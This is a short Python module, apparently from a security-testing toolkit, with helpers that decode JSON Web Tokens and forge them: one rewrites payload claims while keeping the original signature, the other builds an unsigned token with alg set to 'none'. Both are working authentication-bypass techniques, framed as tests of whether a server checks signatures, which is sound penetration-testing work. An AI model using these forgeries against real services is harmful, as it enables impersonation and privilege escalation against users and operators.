# core/jwt_utils.py
import base64
import json


def _b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def _b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def decode_jwt(token: str):
    """Devuelve (header, payload, signature_b64)."""
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("JWT inválido: no tiene 3 segmentos.")
    header = json.loads(_b64url_decode(parts[0]))
    payload = json.loads(_b64url_decode(parts[1]))
    return header, payload, parts[2]


def tamper_claim(token: str, new_claims: dict) -> str:
    """
    Modifica claims del payload y CONSERVA la firma original.
    Si el servidor acepta esto → no valida la firma (Broken Authentication).
    """
    header, payload, sig = decode_jwt(token)
    payload.update(new_claims)
    new_header  = _b64url_encode(json.dumps(header,  separators=(",", ":")).encode())
    new_payload = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{new_header}.{new_payload}.{sig}"


def alg_none(token: str) -> str:
    """Construye un JWT con alg='none' y sin firma (prueba clásica de bypass)."""
    header, payload, _ = decode_jwt(token)
    header["alg"] = "none"
    new_header  = _b64url_encode(json.dumps(header,  separators=(",", ":")).encode())
    new_payload = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{new_header}.{new_payload}."
